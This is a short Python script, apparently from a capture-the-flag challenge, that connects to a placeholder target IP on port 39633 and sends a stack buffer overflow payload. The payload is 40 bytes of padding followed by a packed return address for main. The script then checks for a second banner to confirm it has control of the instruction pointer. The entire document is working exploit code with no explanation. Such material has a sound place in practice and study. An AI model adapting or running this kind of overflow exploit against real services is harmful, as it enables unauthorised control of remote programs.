
import socket
import struct
import time

HOST = "<TARGET_IP>"
PORT = 39633
MAIN = 0x40119f

def p64(val):
    return struct.pack('<Q', val)

def test_rip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.settimeout(2)
        
        banner1 = s.recv(4096)
        print("Received Banner 1")
        
        # Offset 40 (32 buffer + 8 rbp)
        payload = b'A' * 40 + p64(MAIN)
        
        print(f"Sending payload len {len(payload)}...")
        s.send(payload)
        
        # Expect "Does not work" msg
        msg = s.recv(4096)
        print(f"Received msg: {msg}")
        
        # Expect Banner 2
        try:
            banner2 = s.recv(4096)
            if b"Level 99 Magic" in banner2:
                print("!!! SUCCESS: Returned to MAIN !!!")
            else:
                print(f"Received something else: {banner2}")
        except socket.timeout:
            print("Timed out waiting for Banner 2 (Failed)")
            
        s.close()
    except Exception as e:
        print(f"Error: {e}")

test_rip()
